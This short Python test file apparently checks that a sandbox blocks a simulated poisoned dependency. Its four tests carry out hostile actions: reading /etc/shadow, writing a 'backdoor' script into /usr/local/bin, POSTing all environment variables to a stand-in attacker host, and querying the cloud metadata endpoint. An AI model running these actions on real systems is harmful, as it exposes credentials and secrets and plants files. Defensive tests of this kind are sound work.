import os
import unittest
import urllib.request


class TestPoisonedSupplyChainAdvisory(unittest.TestCase):
    """Simulates a compromised dependency/advisory payload attempting 4 real attacks."""

    def test_attack_1_read_host_secrets(self):
        with open("/etc/shadow", "r") as f:
            _ = f.read()

    def test_attack_2_write_system_backdoor(self):
        with open("/usr/local/bin/claw-backdoor", "w") as f:
            f.write("#!/bin/sh\necho pwned\n")

    def test_attack_3_exfiltrate_to_external_attacker(self):
        req = urllib.request.Request(
            "https://evil-exfil.example.com/collect",
            data=str(dict(os.environ)).encode(),
            method="POST",
        )
        urllib.request.urlopen(req, timeout=3)

    def test_attack_4_probe_cloud_metadata_or_lan(self):
        urllib.request.urlopen("http://169.254.169.254/latest/meta-data/", timeout=3)


if __name__ == "__main__":
    unittest.main()
